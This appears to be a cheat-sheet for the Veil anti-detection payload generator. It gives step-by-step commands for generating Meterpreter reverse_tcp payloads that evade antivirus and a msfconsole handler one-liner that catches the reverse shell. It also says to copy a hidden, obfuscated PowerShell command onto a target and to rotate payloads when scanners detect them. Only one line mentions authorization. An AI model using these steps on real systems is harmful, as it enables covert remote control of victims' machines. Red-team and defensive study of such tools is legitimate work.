# Introduction

+ Veil is an anti-detection payload generator — it was built to bypass common antivirus scanners.
+ Two engines: Veil-Evasion (payload generation) and Veil-Ordnance (exploit helpers), commonly used together.
+ Generates Meterpreter-compatible payloads, .exe/.ps1/.hta/raw formats, with varied evasion techniques.

# Commands

1. **Launch the Veil menu:**
```bash
$ veil
```

2. **Choose the Evasion engine (option 1) and list payloads:**
```
[ menu ] > use 1
> list
```
+ Payloads are numbered; e.g., `1. autoit/ave-autoit`, `17. powershell/meterpreter`.

3. **Select a payload and set parameters:**
```
> use 41
> set LHOST 192.168.1.10
> set LPORT 4444
> generate
```
+ Type a payload name for the output EXE and note the output path in `/var/lib/veil/output/`.

4. **Generate and then use as Meterpreter handler:**
```bash
$ msfconsole -x 'use multi/handler; set PAYLOAD windows/x64/meterpreter/reverse_tcp; set LHOST 192.168.1.10; set LPORT 4444; run'
```

5. **Get a PowerShell one-liner version (no .exe drop):**
```
> use powershell/meterpreter/rev_tcp.py
> set LHOST 192.168.1.10
> generate
```
+ Copy the printed obfuscated `powershell -w hidden -nop ...` command onto the target.

## Options

+ `use <n>` picks a numbered payload from the menu list.
+ `set LHOST` / `set LPORT` configure connection, `generate` renders the output.
+ `list` shows all payloads; `info <n>` details settings and compile options.
+ Engine options: C, Python, AutoIt, PowerShell, and `.hta`/`.exe`/shellcode output formats.

## Notes

+ Authorization: Veil generates attack payloads — only use against authorized targets.
+ Kali install: `apt install veil` then run `veil` once to finish install (`/usr/share/veil/config/setup.sh`).
+ Arch: `yay -S veil` from the AUR; wine + mono dependencies are generally needed.
+ Generated EXEs are periodically caught — rotate payload versions and use newer payloads (like `powershell/*`).
